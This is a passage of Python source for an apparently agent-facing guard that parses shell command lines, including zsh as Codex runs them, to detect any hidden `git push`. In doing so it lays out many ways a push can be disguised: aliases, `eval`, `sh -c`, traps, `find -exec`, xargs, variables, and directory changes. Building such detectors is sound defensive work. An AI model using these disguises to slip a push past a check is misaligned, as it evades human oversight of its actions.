        return any(every.get(name, 0) > read.get(name, 0) for name in ("HOME", "XDG_CONFIG_HOME"))

    def reads(self, text: str):
        self.read += len(text)
        if self.read > 2 * len(self.text) + MOST_READ:
            raise TooComplexError

    def expands(self, characters: int, words: int):
        """What putting the line's variables in a command's words made: in all, at most as
        many characters as are read (Tally.reads), and MOST_WORDS words."""
        self.made += characters
        self.made_words += words
        if self.made > 2 * len(self.text) + MOST_READ or self.made_words > MOST_WORDS:
            raise TooComplexError

    @property
    def zsh(self) -> bool:
        """Run by another shell than bash or sh (zsh, as Codex runs commands): what it reads
        otherwise (`$B:t`, `$B[2]`, `cdpath`, a pipe's last command in the shell itself) is
        taken as not known here."""
        return self.shell not in {"", "bash", "sh", "dash"}

    @property
    def modifiers(self) -> bool:
        """Whether a word may carry zsh's modifiers or subscripts (`$B:t`, `$B[2]`: not known
        here): read by zsh, or in a line zsh handed to another shell (`sh -c "… $B:t"`: zsh
        put those in, in its double quotes)."""
        return self.zsh or self.outer_zsh

    def moved(self, folder: str, path: str, physical: bool = False) -> str:
        """The folder `cd path` or `git -C path` moves to from `folder`, counted: `$(pwd)` is
        `folder`, and `$PWD` when the line does not set PWD (here_known), in code a command
        runs only where it started (`here`); the repository's top (a substitution's: TOP) is
        `folder` when that is the line's own and the top of one."""
        self.moves += 1
        if self.moves > MOST_MOVES or len(folder) + len(path) > MOST_PATH:
            raise TooComplexError
        if path.startswith("~") and self.named()[0].get("HOME"):
            return LOST  # A home the line may have set.
        here = HERE_MADE.match(path) or (HERE.match(path) if self.here_known() else None)
        if here and self.here in (None, folder):
            path = "." + path[here.end() :]
        elif top := TOP.match(path):
            if folder != self.start or not Path(folder, ".git").exists():
                return LOST
            path = "." + path[top.end() :]
        return expanded(folder, path, physical)


# Reserved words that open and close the shell's constructs: what is in one may not run (in a
# loop, may run again).
OPENERS = frozenset({"if", "while", "until", "for", "select", "{"})
CLOSERS = frozenset({"fi", "done", "}"})
LOOPS = frozenset({"while", "until", "for", "select"})


# In a joiner: the operators that join or end lists, and parentheses.
OPERATORS = re.compile(r"&&|\|\||;;&?|;&|[;&|\n()]")
# A device a line may name to feed a file it sources (`/dev/stdin`, `/dev/fd/0`, `/proc/…`).
DEVICES = re.compile(r"/dev/(?!null\b)|/proc/")
# A process substitution (`<(…)`, `>(…)`): what it runs, it runs alongside the line.
PROCESS = re.compile(r"[<>]\(")


def compounds(words: list[str]) -> str:
    """The compound commands a simple command's words start ("o": `if`, `while`, `{`, `case`…)
    and end ("c": `fi`, `done`, `}`, `esac`), in order."""
    first = next((i for i, word in enumerate(words) if word not in KEYWORDS), len(words))
    found = "".join("o" if w in OPENERS else "c" if w in CLOSERS else "" for w in words[:first])
    if words[first : first + 1] == ["case"] and not (first and words[first - 1] in LOOPS):
        found += "o"
    elif words[first : first + 1] == ["esac"]:
        found += "c"
    return found


def background(commands: list[tuple[str, list[str]]], joiners: list[str] | None) -> list[bool]:
    """Whether each command is in a list put in the background (`a && b &`, `(a; b) && c &`):
    run in a subshell of its own, in no order with what follows. `joiners`: the commands'
    joiners without case patterns' parentheses (subshells); None when the line's are not
    paired: then every command is, if the line puts any in the background."""
    if joiners is None:
        lone = any("&" in joiner.replace("&&", "") for joiner, _ in commands)
        return [lone] * len(commands)
    marks, starts = [0] * (len(commands) + 1), [0]  # Where the list read in each group started.
    for index, (_, words) in enumerate(commands):
        for part in [*OPERATORS.findall(joiners[index]), *compounds(words)]:
            if part in {"(", "o"}:  # A subshell or a compound command: its lists, its own.
                starts.append(index)
            elif part in {")", "c"}:
                if len(starts) > 1:
                    starts.pop()
            elif part == "&":
                marks[starts[-1]] += 1
                marks[index] -= 1
                starts[-1] = index
            elif part not in {"&&", "||", "|"}:
                starts[-1] = index
    return [running > 0 for running in itertools.accumulate(marks[:-1])]


def in_pipes(commands: list[tuple[str, list[str]]], joiners: list[str] | None) -> list[bool]:
    """Whether each command is in a subshell or a compound command that is part of a pipe
    (`( a; b ) | c`, `case … esac | c`, `c | { a; }`): run alongside the pipe's other
    commands, in no order with them. `joiners` as for background; None: every command is, if
    the line has a pipe."""
    if joiners is None:
        piping = any("|" in joiner.replace("||", "") for joiner, _ in commands)
        return [piping] * len(commands)
    marks, opened = [0] * (len(commands) + 1), []  # Each group open: where, and if piped.
    parts = [OPERATORS.findall(joiner) for joiner in joiners]

    def operators(found: list[str]) -> tuple[list[str], list[str]]:
        """The operator before each part and the one after it, brackets passed (and before
        the end, and after the start), each read once: from each of thousands of "(", all
        before it were read again (32,000 in a line: 3.6 s)."""
        before, last = [], ""
        for part in found:
            before.append(last)
            last = last if part in "()" else part
        after, first = [""] * len(found), ""
        for at in range(len(found) - 1, -1, -1):
            after[at] = first
            first = first if found[at] in "()" else found[at]
        return [*before, last], [*after, first]

    read = [operators(found) for found in parts]
    for index, (_, words) in enumerate(commands):
        before, after = read[index]
        for at, part in enumerate(parts[index]):
            if part == "(":
                opened.append((index, before[at] == "|"))
            elif part == ")" and opened:
                start, piped = opened.pop()
                if piped or after[at] == "|":
                    marks[start] += 1
                    marks[index] -= 1
        for mark in compounds(words):
            if mark == "o":
                opened.append((index, before[-1] == "|"))
            elif opened:
                start, piped = opened.pop()
                following = read[index + 1][1][-1] if index + 1 < len(commands) else ""
                if piped or following == "|":
                    marks[start] += 1
                    marks[index + 1] -= 1
    for start, piped in opened:  # (Open to the line's end: its last `)` is not kept.)
        marks[start] += piped
    return [running > 0 for running in itertools.accumulate(marks[:-1])]


def loop_ends(commands: list[tuple[str, list[str]]]) -> dict[int, int]:
    """Where each loop a line opens ends: the command that opens it, to the one with its
    `done` (the line's last when there is none)."""
    ends, opened = {}, []
    for index, (_, words) in enumerate(commands):
        for word in words:
            if word in LOOPS:
                opened.append(index)
            elif word == "done" and opened:
                ends[opened.pop()] = index
            elif word not in KEYWORDS:
                break
    for index in opened:
        ends[index] = len(commands) - 1
    return ends


# In a joiner: a case's clause ends (`;;`, `;&`, `;;&`), parentheses, and the rest.
JOINER_PARTS = re.compile(r";;&?|;&|[()]|[^;()]+|;")


def subshells(
    commands: list[tuple[str, list[str]]],
) -> tuple[list[str], list[int], list[str]] | None:
    """What the parentheses before each command do, in order: a subshell starts (`(`) or ends
    (`)`); a case pattern's (`(x)`, `x|y)`) do neither. How many subshells each command runs
    in; and its joiner without a case pattern's parentheses. None when they do not pair as
    the shell's do, or a `case` is not read here."""
    events, depths, joiners, depth = [], [], [], 0
    cases: list[int] = []  # The depth of each case being read.
    expecting = worded = opened = False  # A pattern is next; its words, its `(`, seen.
    for joiner, words in commands:
        done, kept = "", ""
        for part in JOINER_PARTS.findall(joiner):
            if part.startswith(";;") or part == ";&":
                if not cases or depth != cases[-1] or expecting:
                    return None
                expecting, worded, opened = True, False, False
            elif part == "(" and expecting:
                if worded or opened:
                    return None
                opened = True
                continue
            elif part == "(":
                depth += 1
                done += "("
            elif part == ")" and expecting:
                if not worded:
                    return None
                expecting = False
                kept += ";"  # (What follows a pattern is a list of its own.)
                continue
            elif part == ")":
                if depth <= (cases[-1] if cases else 0):
                    return None
                depth -= 1
                done += ")"
            kept += part
        first = next((i for i, word in enumerate(words) if word not in KEYWORDS), len(words))
        rest = words[first:]
        if expecting and not worded and not opened and words[:1] == ["esac"]:
            expecting = False
            cases.pop()
        elif expecting:
            worded = worded or bool(words)
        elif rest[:1] == ["case"] and not (first and words[first - 1] in {"for", "select"}):
            if len(rest) < 3 or rest[2] != "in":
                return None
            cases.append(depth)
            expecting, worded, opened = True, len(rest) > 3, False
        elif rest[:1] == ["esac"] and (not cases or cases.pop() != depth):
            return None  # (An `esac` closing no `case` of this depth.)
        events.append(done)
        depths.append(depth)
        joiners.append(kept)
    if cases or expecting:  # (Subshells still open end the line: its last `)` is not kept.)
        return None
    return events, depths, joiners


@dataclass
class Line:
    """What reading a line keeps as it goes: git's own variables it set (`env`; `env_unsure`
    when one may not have been), the values of those it surely set in the one place it sets
    them (`values`: a loop's several, while in it), its folder (LOST when not known; `chain`:
    the mark of the `&&` chain a `cd` that may not have run moved in), what it did to each
    folder's branch, and how many joins were not `&&`, up to each simple command (`marks`).
    What a subshell sets ends with it: each change to `values` and `env` is noted (`undo`) to
    be put back where one ends (restore)."""

    folder: str
    depth: int
    tally: Tally
    env: dict[str, str] = field(default_factory=dict)
    env_unsure: bool = False
    values: dict[str, tuple[str, ...]] = field(default_factory=dict)
    loops: list[tuple[str, int]] = field(default_factory=list)
    switched: dict[str, Switched] = field(default_factory=dict)
    # As 0.1.45 read them: a checkout of a name only "may have gone there" (what counts when
    # git has no branch of that name: Push.alt_new).
    switched_old: dict[str, Switched] = field(default_factory=dict)
    # How many times the folder or a branch may have changed so far (a variable set to the
    # checkout's branch is that branch only while this stays: captured).
    epoch: int = 0
    text: str = ""  # The line itself (says_push).
    saying: bool | None = None

    marks: list[int] = field(default_factory=list)
    chained: list[bool] = field(default_factory=list)  # Only `&&` from its list's start to it.
    chain: int | None = None
    lost: bool = False
    piped: bool = False
    looping: int = 0  # Loops the command being read is in (run again: in no order).
    alongside: bool = False  # In a group that is part of a pipe: in no order with its others.
    undo: list[tuple[dict[str, Any], str, Any]] = field(default_factory=list)
    # Where `cd -` goes (the folder before the last move) and pushd's folders (popd goes to the
    # last): None when not known (before any move, the shell's own: not known).
    previous: str | None = None
    dirs: tuple[str, ...] | None = ()
    # cd as the system goes, for the rest of the line (`set -P`, `set -o physical`, zsh's
    # `setopt chase_links`); `physical_unsure`: whether may not be known (a cd through `..`:
    # then not known); `moded`: whether the line changed either.
    physical: bool = False
    physical_unsure: bool = False
    moded: bool = False
    # Whether a command after the one being read may go to another folder (moves_folder): a
    # trap's code runs as the shell exits, wherever it is then (read_command).
    moves_later: bool = False

    def lose(self):
        """The folder, the one before it and pushd's: not known from here."""
        self.folder, self.chain, self.previous, self.dirs = LOST, None, None, None
        self.epoch += 1

    def says_push(self) -> bool:
        """Whether a word of this line (not of the line running it) may say push, however it
        is quoted: found once a line."""
        if self.saying is None:
            text = squashed(self.text)
            self.saying = "push" in text or "send-pack" in text
        return self.saying

    def put(self, store: dict[str, Any], name: str, value: Any = None):
        """Sets a value the line keeps (`values`, `env`), or drops it (None), noted in `undo`."""
        self.undo.append((store, name, store.get(name)))
        if value is None:
            store.pop(name, None)
        else:
            store[name] = value

    def restore(self, mark: int):
        """Puts back the values and git variables the line had when `undo` was `mark` long."""
        while len(self.undo) > mark:
            store, name, value = self.undo.pop()
            if value is None:
                store.pop(name, None)
            else:
                store[name] = value

    def said(self, name: str) -> tuple[str, ...]:
        """The values a variable the line surely set holds (none when not known: Tally.known,
        asked when one is read)."""
        said = self.values.get(name, ())
        return said if said and self.tally.known(name) else ()

    def value_of(self, name: str) -> str | None:
        """The value a variable holds, when one (a loop's holds several)."""
        said = self.said(name)
        return said[0] if len(said) == 1 else None

    def assign(self, name: str, said: list[str], certain: bool):
        """`name` set to one of these words (`NAME=value`, `for NAME in …`), for the words after
        it: known only when the line surely set it here (`certain`: not in a condition, a
        loop, a subshell or a pipe, nor after `&&` or `||`), at its top (not in a line a
        command runs: `eval`, `sh -c`, a substitution), in no other place (Tally.known, asked
        when it is read: said), and each value is plain text or one substitution's whole."""
        self.put(self.values, name)
        if not certain or self.depth or not NAME.fullmatch(name):
            return
        values = tuple(
            captured(self.epoch) if value == CURRENT else value
            for value in (resolved(value, self.value_of, self.tally.modifiers) for value in said)
        )
        if 0 < len(values) <= MOST_VALUES and all(
            value == MADE_UP or CAPTURED.fullmatch(value) or not UNSETTLED.search(value)
            for value in values
        ):
            self.put(self.values, name, values)

    def cd(self, name: str, arguments: list[str], certain: bool, mark: int):
        """Where `cd` goes (`cd -`: to the folder before; `pushd FOLDER`, and `popd` back to the
        folder pushd left; any other: not known), read as the shell reads it (`cd -P`: as the
        system does; a name that is no folder so, but is one as the system reads it: not
        known, bash goes there). When it may not have run (`certain` is false), only the
        commands of its `&&` chain after it surely run there."""
        rest, target, physical = list(arguments), None, self.physical
        unsure = self.physical_unsure
        while name == "cd" and rest and rest[0].startswith("-") and rest[0] != "-":
            option = rest.pop(0)
            if option == "--":
                break
            if not set(option[1:]) <= set("LPe@"):
                rest = ["-", "-"]  # (An option not read here, `cd -2` in zsh: not known.)
                break
            for letter in option[1:]:  # (The last of -L and -P counts.)
                physical = {"P": True, "L": False}.get(letter, physical)
                unsure = unsure and letter not in "LP"
        before, dirs = self.folder, self.dirs
        if name == "popd":
            if not rest and dirs:
                target, dirs = dirs[-1], dirs[:-1]
        elif name == "cd" and not rest:
            target = "~"
        elif name == "cd" and rest == ["-"]:
            target = self.previous
        elif (name == "cd" and len(rest) == 1 and rest[0] != "-") or (
            name == "pushd" and len(rest) == 1 and not rest[0].startswith(("-", "+"))
        ):
            target = resolved(rest[0], self.value_of, self.tally.modifiers)
            named = self.tally.named()[0]
            if (named.get("CDPATH") or (self.tally.zsh and named.get("cdpath"))) and (
                not target.startswith(("/", ".", "~"))
            ):
                target = None  # Searched in CDPATH's folders first: which, not known.
            if name == "pushd":
                dirs = None if dirs is None else (*dirs, before)
        if target is None or LOST in target or (unsure and ".." in target.split("/")):
            self.lose()  # (Through `..` when `set -P` may have run: as the system goes or not.)
            return
        folder = self.tally.moved(before, target, physical)
        if not physical and LOST not in folder and not Path(folder).is_dir():
            # Not there as the shell reads the name: bash then goes where the system resolves
            # it (a link's `..`: its target's parent). There, if that is a folder: not known.
            system = self.tally.moved(before, target, True)
            if LOST not in system and Path(system).is_dir():
                self.lose()
                return
        self.folder = folder
        self.previous, self.dirs = before, dirs
        self.chain = None if certain else mark
        self.epoch += 1
        if not certain and not self.chained[-1]:  # (`x || cd y && …`: it may not have run.)
            self.lose()

    def end_loops(self, nest: int):
        while self.loops and self.loops[-1][1] > nest:
            self.put(self.values, self.loops.pop()[0])

    def modes(self, name: str, arguments: list[str], certain: bool):
        """How `set` (`-P`, `+P`, `-o physical`; zsh's `-w`, `-o chase_links`), `shopt -s -o
        physical` or zsh's `setopt`/`unsetopt` (`chase_links`, `chase_dots`) has cd read `..`,
        for the rest of the line: as the system goes or as the shell does. One that may not
        have run, or that is not read here (a flag of setopt's, zsh's `set -P`, an option of
        another shell's, a name the line makes up): how is not known."""
        zsh, turned, unsure = self.tally.zsh, None, False

        def take(value: str, on: bool, own: bool):
            nonlocal turned, unsure
            if (found := chase(value, zsh)) is not None and found[1] and own:
                turned = on != found[0]
            elif found is not None or not PLAIN_NAME.fullmatch(value):
                unsure = True

        if name == "set":
            letter = "w" if zsh else "P"  # (zsh's CHASE_LINKS; bash's physical.)
            at = 0
            while at < len(arguments):
                word, at = arguments[at], at + 1
                if word in {"--", "-", "+"} or word[:1] not in {"-", "+"}:
                    break  # (What follows: the positional parameters.)
                on, letters = word[0] == "-", word[1:]
                if not letters.isalpha():
                    unsure = True  # (`--x`, `-$X`: not read here.)
                    continue
                if letter in letters:
                    turned = on
                unsure = unsure or (zsh and "P" in letters)
                if "o" in letters and at < len(arguments):
                    value, at = arguments[at], at + 1
                    take(value, on, True)
        elif name == "shopt":
            flags, names = "", list(arguments)
            while names and names[0].startswith("-") and len(names[0]) > 1 and names[0] != "--":
                flags += names.pop(0)[1:]
            names = names[1:] if names[:1] == ["--"] else names
            setting = ("s" in flags) != ("u" in flags) and set(flags) <= set("psuqo")
            if "o" in flags and (setting or set(flags) - set("pqo")):
                for value in names:
                    take(value, "s" in flags, setting and not zsh)
        else:
            for word in arguments:
                if word[:1] in {"-", "+"}:
                    unsure = True  # (Its own flags: not read here.)
                else:
                    take(word, name == "setopt", zsh)
        if turned is None and not unsure:
            return
        self.moded = True
        if unsure or not certain:
            self.physical_unsure = True
        elif turned is not None:
            self.physical = turned


def chase(option: str, zsh: bool) -> tuple[bool, bool] | None:
    """Whether an option's name is one that has cd go as the system does (bash's `physical`;
    zsh's `chase_links`, `CHASE_DOTS`, `nochaselinks`, case and `_` aside): (negated, whether
    this shell takes it); or None."""
    name = option.lower().replace("_", "")
    negated = name.startswith("no") and name[2:] in {"chaselinks", "chasedots", "physical"}
    base = name[2:] if negated else name
    if base not in {"physical", "chaselinks", "chasedots"}:
        return None
    if zsh:
        return negated, base != "physical"
    return False, option == "physical"


def shell_chases(words: list[str]) -> bool:
    """Whether a shell's options (its words before its script) may have its cd read `..` as
    the system goes: `bash -P`, `-o physical`, zsh's `-w`, `--chase-links`, or an option the
    line makes up."""
    for at, word in enumerate(words):
        if word.startswith(("--", "++")):
            if chase(word[2:].replace("-", ""), True) is not None or not PLAIN_NAME.fullmatch(word):
                return True
        elif word[:1] in {"-", "+"}:
            letters = word[1:]
            if not letters.isalpha() or "P" in letters or "w" in letters:
                return True
            if "o" in letters and at + 1 < len(words):
                value = words[at + 1]
                if chase(value, True) is not None or not PLAIN_NAME.fullmatch(value):
                    return True
    return False


# Where the shells keep aliases as variables (bash's BASH_ALIASES, zsh's aliases).
ALIAS_TABLES = ("BASH_ALIASES", "aliases", "galiases", "saliases")


def aliases_may_push(values: list[str], tally: Tally) -> bool:
    """Whether aliases with these texts may push: any, on a line that says push anywhere (an
    alias's words join the words after it: `alias g=git; g push origin main`); one that holds
    what the line makes up as it runs, or that says push itself."""
    if not values:
        return False
    return tally.says("push") or any(may_push(value) or UNSETTLED.search(value) for value in values)


def moves_folder(joiner: str, words: list[str], devices: bool = False) -> bool:
    """Whether a command may go to another folder (`cd`, an evaluator, a function's
    definition, a command whose name the line makes up). Not `. FILE` or `source FILE`: what
    a file runs is not read here (nor what `sh FILE` runs); unless what it reads may be what
    the line feeds it (`/dev/stdin`; a path in a variable, in a line naming a device:
    `devices`)."""
    first = next((i for i, word in enumerate(words) if word not in KEYWORDS), len(words))
    name, start = command_name(words[first:])
    file = words[first + start] if first + start < len(words) else ""
    sourced = (
        name in {".", "source"}
        and bool(file)
        and not file.startswith(("-", "/dev/", "/proc/"))
        and (bool(PLAIN_NAME.fullmatch(file)) or not devices)
    )
    return bool(
        "()" in joiner.replace(" ", "")
        or name in {"cd", "pushd", "popd", "function"}
        or (name in EVALUATORS and not sourced)
        or (name and not PLAIN_NAME.fullmatch(name))
    )


def read_line(command: str, cwd: str, depth: int, tally: Tally) -> str:
    """Each `git push` in a command line, as the shell would run it, into `tally`: wherever
    `git` stands in a simple command (after `if`, `do`, `{`, `timeout 60`, `env A=b`…), in
    `sh -c '…'`, `eval` and command substitutions, after `cd`, with configuration and variables
    set on the line, and the branch a line made and switched to. Read in one pass: a simple
    command is read up to the first `git`, shell `-c` or `eval` in it. What a command changes
    counts for those after it only where it surely ran: a subshell's changes end with it, a
    piped command's are its own, a conditional `cd` holds for its `&&` chain (after it, the
    folder is not known), and after an evaluator or a function's definition, too. "" once read
    in full, else why not (TOO_COMPLEX; or raises TooComplexError)."""
    if depth > MOST_NESTED:
        return TOO_COMPLEX
    tally.reads(command)
    parsed = tally.parse(command)
    if parsed is None:  # Not a command line the shell runs: read loosely (any alias may run).
        tally.pushes += loose_pushes(command, cwd)
        tally.pushes.append(Push(nested=bool(depth), alias="*", via=Git(cwd, {}, [], False)))
        return ""
    commands, inside = parsed
    if sum(len(words) for _, words in commands) > MOST_WORDS:
        return TOO_COMPLEX
    line = Line(cwd, depth, tally, text=command)
    start_modes = line.physical, line.physical_unsure = tally.modes
    broken, nest, ordered = 0, 0, True
    # Where each open subshell started: its folder, chain, undo mark, nest, and cd's.
    saved: list[tuple[Any, ...]] = []
    devices = bool(DEVICES.search(command))
    moving = [bool(cwd) and moves_folder(*command, devices) for command in commands]
    later = [False] * len(moving)  # (Whether one after each may move: Line.moves_later.)
    for at in range(len(moving) - 2, -1, -1):
        later[at] = later[at + 1] or moving[at + 1]
    ends = loop_ends(commands)
    # The subshells (when their parentheses are not read: after one ends, the folder is not
    # known, and what is in one is not taken for sure).
    paired = subshells(commands)
    doubtful = paired is None
    raw = [re.sub(r"[^()]", "", joiner) for joiner, _ in commands] if doubtful else []
    events, depths, joiners = paired or (raw, [], None)
    jobs = background(commands, joiners)
    pipes = in_pipes(commands, joiners)
    tally.background = tally.background or bool(PROCESS.search(command))
    # Loops run again after a command in them went elsewhere (not in a subshell of their own).
    loops_moving = list(itertools.accumulate(moving, initial=0))  # How many, before each.
    lost_loops, budget = set(), 4 * len(commands) + 64
    for start, end in ends.items():
        if loops_moving[end + 1] == loops_moving[start]:
            continue
        budget -= end - start + 1
        if (
            doubtful
            or budget < 0
            or any(moving[at] and depths[at] <= depths[start] for at in range(start, end + 1))
        ):
            lost_loops.add(start)
    for index, (joiner, words) in enumerate(commands):
        # A pipe's commands are one item of its list (`a && b | c && d`: b | c runs if a did,
        # and d if c did): `&&` and `|` go on with the chain.
        going_on = joiner.replace("\n", "") in {"&&", "|"}
        broken += bool(index) and not going_on
        line.marks.append(broken)
        operators = joiner.replace("&&", "")
        listed = not index or bool(set(operators) & set(";\n&("))  # A list starts here.
        line.chained.append(listed or (going_on and line.chained[-1]))
        after = commands[index + 1][0] if index + 1 < len(commands) else ""
        for event in events[index]:  # A subshell's changes end with it.
            if event == "(":
                saved.append(
                    (line.folder, line.chain, len(line.undo), nest, line.previous, line.dirs,
                     line.physical, line.physical_unsure)
                )  # fmt: skip
            elif doubtful:
                line.lose()
                del saved[-1:]
            elif saved:
                (line.folder, line.chain, mark, _, line.previous, line.dirs, line.physical,
                 line.physical_unsure) = saved.pop()  # fmt: skip
                line.restore(mark)
                line.epoch += 1
        line.lost = line.lost or "()" in joiner.replace(" ", "")  # A function: called anywhere.
        if line.lost or (line.chain is not None and line.chain != broken):
            if cwd:
                line.lose()
            else:
                line.chain = None
        first = next((i for i, word in enumerate(words) if word not in KEYWORDS), len(words))
        for word in words[:first]:
            nest += (word in OPENERS) - (word in CLOSERS)
            line.looping += (word in LOOPS) - (word == "done")
            if word == "done":
                line.end_loops(nest)
        if index in lost_loops:
            line.lose()  # Run again after a `cd` in it: not known.
        rest = words[first:]
        name, start = command_name(rest)
        nest += (name == "case") - (name == "esac")
        ordered = ordered and nest >= 0
        before, following = joiner.rsplit("(", 1)[-1], after.split(")", 1)[0]
        # In a pipe: a subshell of its own (what it changes is its own). In the background:
        # in order with its list only (a `cd` there holds for its `&&` chain).
        piped = "|" in before.replace("||", "") or "|" in following.replace("||", "")
        tally.background = tally.background or "&" in joiner.replace("&&", "")
        line.piped = piped or jobs[index]
        line.alongside = pipes[index]
        # Surely run, in order, where it stands: in its subshell (from its start), if in one.
        opening = joiner.rsplit("(", 1)[-1] if "(" in events[index] else joiner
        certain = ordered and not line.piped and not set(opening) - set(";\n)")
        if doubtful:
            certain = certain and nest == 0 and not saved
        else:
            certain = certain and nest == (saved[-1][3] if saved else 0)
        # zsh's `command` runs no builtin (an external one, maybe none), and its `time` takes no
        # options (`time -p cd x` runs `-p`): what such a builtin would change may not be.
        wrapped = rest[: start - 1] if start else []
        unrun = tally.zsh and any(w == "command" or w.startswith("-") for w in wrapped)
        if rest and all(isinstance(word, Assignment) for word in rest):
            set_variables(line, rest, certain)  # `NAME=value` alone: for what follows.
        elif name == "export":
            set_variables(line, rest[start:], certain and not unrun)
        elif first and words[first - 1] in {"for", "select"} and len(rest) > 1 and rest[1] == "in":
            line.loops.append((rest[0], nest))
            line.assign(rest[0], rest[2:], certain=True)  # Each of those, in turn, in the loop.
        elif name in {"set", "shopt", "setopt", "unsetopt"}:
            line.modes(name, rest[start:], certain and not unrun)
        elif name in {"cd", "pushd", "popd"}:
            if cwd and unrun:
                line.lose()
            elif cwd and not piped:
                line.cd(name, rest[start:], certain, broken)
            elif cwd and tally.zsh:
                line.lose()  # zsh runs a pipe's last command in the shell itself.
        else:
            line.moves_later = later[index]
            if why := read_command(words, index, line):
                return why
            if name == "alias" and aliases_may_push(
                [word.partition("=")[2] for word in rest[start:] if "=" in word], tally
            ):
                tally.pushes.append(Push(unknown=True))  # A name that may push from here on.
            if (not piped or tally.zsh) and (name == "function" or moving[index]):
                # (It may have run `set -P`; in zsh, a pipe's last command runs in the shell.)
                line.physical_unsure = line.moded = True
                if cwd:
                    line.lose()  # It may have gone elsewhere.
                    line.lost = line.lost or name == "function"
        if len(line.env) > MOST_GIT_ENV:
            return TOO_COMPLEX
    # What its command substitutions run: lines of their own, in the folder the line starts in
    # (not known when a command of it may go elsewhere first).
    inner = LOST if any(moving) else cwd
    for body in inside:
        tally.modes = (start_modes[0], start_modes[1] or line.moded)  # (Where it stands: as there.)
        if (may_push(body, switching=True) or may_alias(squashed(body))) and (
            why := read_line(body, inner, depth + 1, tally)
        ):
            return why
    return ""


def set_variables(line: Line, words: list[str], certain: bool):
    """The variables these assignments set, for what follows on the line: git's own (its
    configuration; when one may not have been set, git's configuration is not known), and any
    whose value is plain text (put in a later refspec: Line.assign)."""
    for word in words:
        if not isinstance(word, Assignment):
            continue
        name, _, value = word.partition("=")
        table = name.split("[", 1)[0].rstrip("+")
        if table in ALIAS_TABLES and aliases_may_push([value], line.tally):
            line.tally.pushes.append(Push(unknown=True))  # An alias that may push.
        if table == "options" and line.tally.zsh:  # (zsh's options, by name: `chase_links`…)
            line.physical_unsure = line.moded = True
        if name.startswith("GIT_"):
            if certain:
                line.put(line.env, name, value)
            else:
                line.env_unsure = True
        line.assign(name, [value], certain)


def git_variables(words: list[str]) -> dict[str, str]:
    """git's own variables these `NAME=value` words set (others say nothing of a push)."""
    found = {}
    for word in words:
        name, has, value = word.partition("=")
        if has and name.startswith("GIT_") and ASSIGNMENT.match(word):
            found[name] = value
    return found


def read_command(words: list[str], index: int, line: Line) -> str:
    """One simple command, read up to its first `git`, shell `-c` or `eval`; through the
    commands that run another (`env -C DIR`: there; `find … -execdir`: in folders not known;
    `xargs`, `parallel`, `fd -x`: with words they add to it, not known here)."""
    local: dict[str, str] = {}
    folder, feeds, found = line.folder, "", False
    first = words[0] if words else ""
    first_name = program_of(first)  # (In any case, as the system finds it: `FIND`, `ENV`.)
    plain = PLAIN_NAME.fullmatch(first) and first_name not in FED_WRAPPERS and first not in KEYWORDS
    named = [] if plain else unwrapped(words)[0][:1]  # (The command, past `env`, `if`… only.)
    if named and UNSETTLED.search(named[0]) and line.says_push():
        line.tally.pushes.append(Push(unknown=True, anonymous=True))  # (Its name: not known.)
    elif (named and UNSETTLED.search(named[0])) or (
        first_name in RUNNERS and any(UNSETTLED.search(word) for word in words)
    ):  # (A git it names may run an alias that pushes: `$G p`, `find … -exec $G p`.)
        via = Git(line.folder, {}, words, False)
        line.tally.pushes.append(Push(nested=bool(line.depth), alias="$", via=via))
    for position, word in enumerate(words):
        if ASSIGNMENT.match(word):
            local.update(git_variables([word]))
            continue
        if line.tally.zsh and word.startswith("=") and len(word) > 1:
            word = word[1:]  # (zsh's `=git`: git's path.)
        program = program_of(word)
        if program == "git":
            here = {**line.env, **local} if local else line.env
            if line.env_unsure:  # git's own variables, maybe set: what it does, not known.
                here = {**here, "GIT_CONFIG_PARAMETERS": "push alias.", "GIT_DIR": "?"}
            given = [word, *words[position + 1 :]]
            if found:  # (`find … -exec git … ;`: its words end at find's `;` or `+`.)
                given = list(itertools.takewhile(lambda word: word not in {";", "+"}, given))
                if any("{}" in word for word in given):  # A found file's name: not known.
                    folder, feeds = LOST, feeds or "{}"
            for run in expansions(given, line.said, line.tally):
                read_git(run, here, index, line, folder, feeds)
            return ""
        if program in SHELLS:  # Its words are its own: a script's (`-c`), or a file's.
            script = shell_script(words, position)
            if script is None:
                return ""
            # Read as that shell reads it; cd as the system goes if its options say so, or if
            # the line may hand it bash's options (SHELLOPTS).
            options = words[position + 1 :]
            chases = shell_chases(options) or line.tally.says("shellopts")
            return read_code(script, line, folder, program, (False, chases))
        if program == "eval":
            return read_code(" ".join(words[position + 1 :]), line, folder)
        if program == "trap":  # (Its code, run by the shell later: QA's I-trap on 0.1.80.)
            # As the shell exits or on a signal: in a folder not known where the line may go
            # elsewhere after it (as a function called later is read).
            code = trap_code(words[position:])
            there = LOST if line.moves_later else folder
            return "" if code is None else read_code(code, line, there)
        if program == "emulate":  # (zsh's: `emulate sh -c '…'` runs code, as eval does.)
            after = words[position + 1 :]
            script = after[after.index("-c") + 1] if "-c" in after[:-1] else None
            return "" if script is None else read_code(script, line, folder)
        if program == "env":
            moved, script = env_options(words[position + 1 :])
            if moved == LOST:
                folder = LOST  # An option not read here.
            elif moved is not None:
                target = resolved(moved, line.value_of, line.tally.modifiers)
                folder = LOST if LOST in folder else line.tally.moved(folder, target, True)
            if script is not None:
                return read_code(script, line, folder)
        elif program == "find":
            found = True
            if {"-execdir", "-okdir"} & set(words[position + 1 :]):
                folder = LOST  # Each found file's folder.
        elif program in FEEDERS:
            feeds = feeds or placeholder(program, words[position + 1 :])
    if pushed_by_a_name(words) and line.says_push():
        line.tally.pushes.append(Push(unknown=True, anonymous=True))  # (`find … -exec $G push`.)
    return ""


def pushed_by_a_name(words: list[str]) -> bool:
    """Whether a command that runs no git it names may run one a variable or a substitution
    names, with `push` (or `send-pack`) after it: a command it runs (`find … -exec`, `watch`,
    `caffeinate`), whatever runs it."""
    named = False
    for word in words:
        named = named or bool(UNSETTLED.search(word))
        if named and word in {"push", "send-pack"}:
            return True
    return False


# Commands that run another with words of their own added (each line of their input, a found
# file's name), unless told where to put them (`xargs -I {}`); and others that run one.
FEEDERS = frozenset({"xargs", "parallel", "fd", "fdfind"})
RUNNERS = FEEDERS | {"find", "watch"}


def placeholder(program: str, words: list[str]) -> str:
    """What a feeder puts its words in place of (`xargs -I R`, `-J R`, `--replace[=R]`, `-i`),
    or "*" when it adds them at the end (or where cannot be told)."""
    if program == "xargs":
        for at, word in enumerate(words):
            name, has, value = word.partition("=")
            if name == "--replace":
                return value if has and value else "{}"
            if word in {"-I", "-J"} and at + 1 < len(words):
                return words[at + 1] or "*"
